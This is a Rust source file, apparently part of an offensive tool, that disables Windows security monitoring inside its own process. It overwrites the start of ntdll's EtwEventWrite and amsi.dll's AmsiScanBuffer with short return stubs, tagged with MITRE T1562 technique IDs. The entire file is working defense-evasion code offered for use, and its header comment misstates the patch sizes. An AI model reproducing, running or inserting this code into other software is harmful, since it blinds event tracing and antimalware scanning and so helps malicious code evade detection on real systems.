// In-process defense evasion: ETW provider stub and AMSI scan stub.
// Both are 5-byte patches in our own address space; nothing global changes.
use windows::core::{PCSTR, PCWSTR};
use windows::Win32::System::LibraryLoader::{GetModuleHandleW, GetProcAddress};

fn wide(s: &str) -> Vec<u16> {
    s.encode_utf16().chain(std::iter::once(0)).collect()
}

unsafe fn patch(module: &str, func: &str, bytes: &[u8]) -> bool {
    let m = wide(module);
    let Ok(h) = GetModuleHandleW(PCWSTR(m.as_ptr())) else {
        return false;
    };
    let f = format!("{func}\0");
    let Some(p) = GetProcAddress(h, PCSTR(f.as_ptr())) else {
        return false;
    };
    let addr = p as usize as *mut u8;
    if std::env::var_os("EVDEBUG").is_some() {
        eprintln!("target {module}!{func} at {addr:p}");
    }
    // Win32 path: reliable on ntdll pages under Wine too (the direct-syscall
    // path trips over Wine's per-thread dispatcher page).
    use windows::Win32::System::Memory::{
        VirtualProtect, PAGE_EXECUTE_READWRITE, PAGE_PROTECTION_FLAGS,
    };
    let mut old = PAGE_PROTECTION_FLAGS(0);
    if VirtualProtect(
        addr as *const core::ffi::c_void,
        bytes.len(),
        PAGE_EXECUTE_READWRITE,
        &mut old,
    )
    .is_err()
    {
        return false;
    }
    let old = old.0;
    if std::env::var_os("EVDEBUG").is_some() {
        eprintln!("patch {module}!{func} at {addr:p} old={old:#x}");
    }
    std::ptr::copy_nonoverlapping(bytes.as_ptr(), addr, bytes.len());
    // code must stay executable even if the loader reported it non-exec
    let restore = if old & 0x20 != 0 { old } else { old | 0x20 };
    let mut back = PAGE_PROTECTION_FLAGS(0);
    let _ = VirtualProtect(
        addr as *const core::ffi::c_void,
        bytes.len(),
        PAGE_PROTECTION_FLAGS(restore),
        &mut back,
    );
    true
}

/// ntdll!EtwEventWrite -> xor eax,eax; ret (T1562.006).
pub fn patch_etw() -> bool {
    unsafe { patch("ntdll.dll", "EtwEventWrite", &[0x33, 0xC0, 0xC3]) }
}

/// amsi!AmsiScanBuffer -> mov eax, 0x80070057; ret (T1562.001).
/// The DLL is loaded first so the patch exists before anything scans.
pub fn patch_amsi() -> bool {
    unsafe {
        let n = wide("amsi.dll");
        let _ = windows::Win32::System::LibraryLoader::LoadLibraryW(PCWSTR(n.as_ptr()));
        patch(
            "amsi.dll",
            "AmsiScanBuffer",
            &[0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3],
        )
    }
}

pub struct State {
    pub etw: bool,
    pub amsi: bool,
}

static REPORT: std::sync::atomic::AtomicU8 = std::sync::atomic::AtomicU8::new(0);

pub fn apply_all() -> State {
    let st = State {
        etw: patch_etw(),
        amsi: patch_amsi(),
    };
    let mut bits = 0u8;
    if st.etw {
        bits |= 1;
    }
    if st.amsi {
        bits |= 2;
    }
    REPORT.store(bits, std::sync::atomic::Ordering::Relaxed);
    st
}

pub fn report() -> (bool, bool) {
    let b = REPORT.load(std::sync::atomic::Ordering::Relaxed);
    (b & 1 != 0, b & 2 != 0)
}
